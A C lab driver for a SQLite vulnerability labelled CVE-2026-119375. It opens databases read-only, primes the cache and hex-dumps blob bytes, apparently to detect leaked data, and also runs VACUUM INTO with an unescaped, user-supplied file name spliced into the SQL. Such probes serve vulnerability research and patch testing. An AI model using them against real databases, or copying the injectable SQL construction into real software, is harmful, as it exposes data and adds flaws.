/* wal_probe.c - CVE-2026-119375 lab driver (SQLite 3.53.0 / 3.55.0).
 *   wal_probe leak <db>       : READONLY open, PRAGMA cache_size=16, read prime, then t
 *   wal_probe vac  <db> <out> : READONLY open, VACUUM main INTO out, then dump out.t
 */
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include "sqlite3.h"

static void show_tail(sqlite3 *db, const char *tag) {
  sqlite3_stmt *st = 0;
  int rc = sqlite3_prepare_v2(db,
      "SELECT length(b), hex(substr(b,1,24)), hex(substr(b,497,64)), hex(substr(b,1000,64)) FROM t",
      -1, &st, 0);
  if (rc != SQLITE_OK) { printf("%s: prepare rc=%d err=%s\n", tag, rc, sqlite3_errmsg(db)); return; }
  while ((rc = sqlite3_step(st)) == SQLITE_ROW) {
    printf("%s: len=%d b1=%s\n%s: @497=%s\n%s: @1000=%s\n", tag,
           sqlite3_column_int(st, 0), sqlite3_column_text(st, 1),
           tag, sqlite3_column_text(st, 2), tag, sqlite3_column_text(st, 3));
  }
  printf("%s: step end rc=%d err=%s\n", tag, rc, sqlite3_errmsg(db));
  sqlite3_finalize(st);
}

int main(int argc, char **argv) {
  if (argc >= 3 && !strcmp(argv[1], "leak")) {
    sqlite3 *db = 0;
    int rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
    printf("open(RO) rc=%d err=%s\n", rc, db ? sqlite3_errmsg(db) : "-");
    if (rc) return 2;
    char *err = 0;
    rc = sqlite3_exec(db, "PRAGMA cache_size=16", 0, 0, &err);
    printf("cache_size rc=%d err=%s\n", rc, err ? err : "-");
    sqlite3_free(err); err = 0;
    {
      const char *zPrime = (argc > 3 ? argv[3] : "SELECT count(*) FROM prime");
      int nrep = (argc > 4 ? atoi(argv[4]) : 1);
      int i;
      for (i = 0; i < nrep; i++) {
        rc = sqlite3_exec(db, zPrime, 0, 0, &err);
        printf("prime[%d] rc=%d err=%s\n", i, rc, err ? err : "-");
        sqlite3_free(err); err = 0;
      }
    }
    show_tail(db, "leak");
    sqlite3_close(db);
    return 0;
  }
  if (argc >= 4 && !strcmp(argv[1], "vac")) {
    sqlite3 *db = 0;
    int rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
    printf("open(RO) rc=%d err=%s\n", rc, db ? sqlite3_errmsg(db) : "-");
    if (rc) { if (db) sqlite3_close(db); return 2; }
    remove(argv[3]);
    char sql[1024];
    snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
    char *err = 0;
    rc = sqlite3_exec(db, sql, 0, 0, &err);
    printf("VACUUM rc=%d extended=%d err=%s\n", rc, sqlite3_extended_errcode(db), err ? err : "(none)");
    sqlite3_free(err);
    sqlite3_close(db);
    sqlite3 *o = 0;
    rc = sqlite3_open_v2(argv[3], &o, SQLITE_OPEN_READONLY, 0);
    if (rc == 0) { show_tail(o, "out"); sqlite3_close(o); }
    else printf("out open rc=%d\n", rc);
    return 0;
  }
  fprintf(stderr, "usage: %s leak <db> | vac <db> <out>\n", argv[0]);
  return 1;
}
